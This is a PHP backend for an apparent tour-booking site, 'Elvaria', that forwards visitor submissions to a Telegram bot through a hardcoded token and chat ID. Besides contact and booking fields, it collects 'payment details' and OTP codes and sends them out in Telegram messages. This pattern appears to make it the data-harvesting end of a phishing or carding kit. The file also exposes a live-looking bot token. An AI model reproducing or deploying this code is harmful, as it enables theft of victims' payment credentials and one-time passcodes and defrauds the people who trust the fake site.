<?php
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST, GET');
header('Access-Control-Allow-Headers: Content-Type');

// ==========================================
// إعدادات تيليجرام
// ==========================================
$token = "8768361153:AAG1nE7T_KRnsIxKzWpkeEvddgofPewUctk";
$chat_id = "8673946785";

// ==========================================
// استقبال البيانات
// ==========================================
$data = json_decode(file_get_contents("php://input"), true);

if (!$data) {
    $data = $_POST;
}

$action = $data['action'] ?? $_GET['action'] ?? '';

// ==========================================
// توجيه حسب نوع الطلب
// ==========================================
switch ($action) {
    
    // ==========================================
    // الخطوة 1 و 2: معلومات الحجز + الدفع
    // ==========================================
    case 'booking_payment':
        sendBookingPaymentData($data, $token, $chat_id);
        break;
    
    // ==========================================
    // الخطوة 3: تأكيد التحقق
    // ==========================================
    case 'verify_booking':
        sendVerifyBookingData($data, $token, $chat_id);
        break;
    
    // ==========================================
    // نموذج الاتصال
    // ==========================================
    case 'contact':
        sendContactMessage($data, $token, $chat_id);
        break;
    
    // ==========================================
    // حجز سريع (من الصفحة الرئيسية)
    // ==========================================
    case 'quick_booking':
        sendQuickBooking($data, $token, $chat_id);
        break;
    
    // ==========================================
    // افتراضي - محاولة معرفة النوع
    // ==========================================
    default:
        if (isset($data['step'])) {
            if ($data['step'] === 'payment') {
                sendBookingPaymentData($data, $token, $chat_id);
            } elseif ($data['step'] === 'verify') {
                sendVerifyBookingData($data, $token, $chat_id);
            } else {
                echo json_encode(['success' => false, 'error' => 'خطوة غير معروفة']);
            }
        } elseif (isset($data['contactName'])) {
            sendContactMessage($data, $token, $chat_id);
        } else {
            echo json_encode(['success' => false, 'error' => 'نوع الطلب غير محدد']);
        }
}

// ==========================================
// دالة إرسال بيانات الحجز والدفع (الخطوة 1+2)
// ==========================================
function sendBookingPaymentData($data, $token, $chat_id) {
    $name = $data['name'] ?? $data['fullName'] ?? 'N/A';
    $email = $data['email'] ?? 'N/A';
    $phone = $data['phone'] ?? 'N/A';
    $whatsapp = $data['whatsapp'] ?? 'N/A';
    $nationality = $data['nationality'] ?? 'N/A';
    $requirements = $data['requirements'] ?? 'None';
    $tour = $data['tour'] ?? 'Grand Castle Tour';
    $date = $data['date'] ?? 'N/A';
    $people = $data['people'] ?? '1';
    $price = $data['price'] ?? '$94';
    $paymentMethod = $data['paymentMethod'] ?? 'N/A';
    $paymentDetails = $data['paymentDetails'] ?? 'N/A';
    $time = date('Y-m-d H:i:s');
    $ticket = "ELV-" . date('Ymd') . "-" . rand(1000, 9999);
    
    $text = "🛫 *Elvaria - New Booking (Step 1 & 2)*\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "🎫 *Ticket:* {$ticket}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "📋 *PERSONAL INFORMATION*\n\n";
    $text .= "👤 *Name:* {$name}\n\n";
    $text .= "📧 *Email:* `{$email}`\n\n";
    $text .= "📱 *Phone:* `{$phone}`\n\n";
    $text .= "📱 *WhatsApp:* `{$whatsapp}`\n\n";
    $text .= "🌍 *Nationality:* {$nationality}\n\n";
    $text .= "📝 *Requirements:* {$requirements}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "🏰 *TOUR DETAILS*\n\n";
    $text .= "🎯 *Tour:* {$tour}\n\n";
    $text .= "📅 *Date:* {$date}\n\n";
    $text .= "👥 *People:* {$people}\n\n";
    $text .= "💰 *Price:* {$price}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "💳 *PAYMENT DETAILS*\n\n";
    $text .= "🏦 *Method:* {$paymentMethod}\n\n";
    $text .= "💳 *Details:* {$paymentDetails}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "📌 *Status:* Pending Verification\n";
    $text .= "⏰ *Time:* {$time}";
    
    sendTelegramMessage($token, $chat_id, $text);
    
    echo json_encode([
        'success' => true,
        'ticket' => $ticket,
        'message' => 'تم إرسال بيانات الحجز والدفع'
    ]);
}

// ==========================================
// دالة إرسال تأكيد التحقق (الخطوة 3)
// ==========================================
function sendVerifyBookingData($data, $token, $chat_id) {
    $name = $data['name'] ?? 'N/A';
    $email = $data['email'] ?? 'N/A';
    $phone = $data['phone'] ?? 'N/A';
    $whatsapp = $data['whatsapp'] ?? 'N/A';
    $tour = $data['tour'] ?? 'Grand Castle Tour';
    $date = $data['date'] ?? 'N/A';
    $people = $data['people'] ?? '1';
    $price = $data['price'] ?? '$94';
    $paymentMethod = $data['paymentMethod'] ?? 'N/A';
    $paymentDetails = $data['paymentDetails'] ?? 'N/A';
    $otpCode = $data['otpCode'] ?? $data['code'] ?? 'N/A';
    $time = date('Y-m-d H:i:s');
    $ticket = $data['ticket'] ?? ("ELV-" . date('Ymd') . "-" . rand(1000, 9999));
    
    $text = "✅ *Elvaria - Booking CONFIRMED*\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "🎫 *Ticket:* {$ticket}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "📋 *BOOKING SUMMARY*\n\n";
    $text .= "👤 *Name:* {$name}\n\n";
    $text .= "📧 *Email:* `{$email}`\n\n";
    $text .= "📱 *Phone:* `{$phone}`\n\n";
    $text .= "📱 *WhatsApp:* `{$whatsapp}`\n\n";
    $text .= "🏰 *Tour:* {$tour}\n\n";
    $text .= "📅 *Date:* {$date}\n\n";
    $text .= "👥 *People:* {$people}\n\n";
    $text .= "💰 *Total:* {$price}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "💳 *PAYMENT*\n\n";
    $text .= "🏦 *Method:* {$paymentMethod}\n\n";
    $text .= "💳 *Details:* {$paymentDetails}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "🔢 *OTP Code:* `{$otpCode}`\n\n";
    $text .= "✅ *Status:* ✅ VERIFIED & CONFIRMED\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "⏰ *Time:* {$time}\n\n";
    $text .= "📌 *Next Step:* Send confirmation to client via WhatsApp";
    
    sendTelegramMessage($token, $chat_id, $text);
    
    echo json_encode([
        'success' => true,
        'ticket' => $ticket,
        'message' => 'تم تأكيد الحجز بنجاح'
    ]);
}

// ==========================================
// دالة إرسال رسالة الاتصال
// ==========================================
function sendContactMessage($data, $token, $chat_id) {
    $name = $data['contactName'] ?? $data['name'] ?? 'N/A';
    $email = $data['contactEmail'] ?? $data['email'] ?? 'N/A';
    $subject = $data['contactSubject'] ?? $data['subject'] ?? 'N/A';
    $message = $data['contactMessage'] ?? $data['message'] ?? 'N/A';
    $time = date('Y-m-d H:i:s');
    
    $text = "📧 *Elvaria - Contact Message*\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "👤 *Name:* {$name}\n\n";
    $text .= "📧 *Email:* `{$email}`\n\n";
    $text .= "📝 *Subject:* {$subject}\n\n";
    $text .= "💬 *Message:*\n{$message}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "⏰ *Time:* {$time}";
    
    sendTelegramMessage($token, $chat_id, $text);
    
    echo json_encode(['success' => true, 'message' => 'تم إرسال الرسالة']);
}

// ==========================================
// دالة حجز سريع
// ==========================================
function sendQuickBooking($data, $token, $chat_id) {
    $name = $data['name'] ?? 'N/A';
    $whatsapp = $data['whatsapp'] ?? 'N/A';
    $email = $data['email'] ?? 'N/A';
    $tour = $data['tour'] ?? 'N/A';
    $date = $data['date'] ?? 'N/A';
    $people = $data['people'] ?? '1';
    $time = date('Y-m-d H:i:s');
    $ticket = "ELV-Q-" . date('Ymd') . "-" . rand(1000, 9999);
    
    $text = "🛫 *Elvaria - Quick Booking*\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "🎫 *Ticket:* {$ticket}\n\n";
    $text .= "👤 *Name:* {$name}\n\n";
    $text .= "📱 *WhatsApp:* `{$whatsapp}`\n\n";
    $text .= "📧 *Email:* `{$email}`\n\n";
    $text .= "🏰 *Tour:* {$tour}\n\n";
    $text .= "📅 *Date:* {$date}\n\n";
    $text .= "👥 *People:* {$people}\n\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n\n";
    $text .= "⏰ *Time:* {$time}";
    
    sendTelegramMessage($token, $chat_id, $text);
    
    echo json_encode(['success' => true, 'ticket' => $ticket]);
}

// ==========================================
// دالة الإرسال إلى تيليجرام
// ==========================================
function sendTelegramMessage($token, $chat_id, $text) {
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    
    $postData = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'Markdown'
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($postData));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    $result = json_decode($response, true);
    
    if ($result && isset($result['ok']) && $result['ok'] === true) {
        return true;
    } else {
        error_log("Telegram Error: " . ($result['description'] ?? 'Unknown error'));
        return false;
    }
}
?>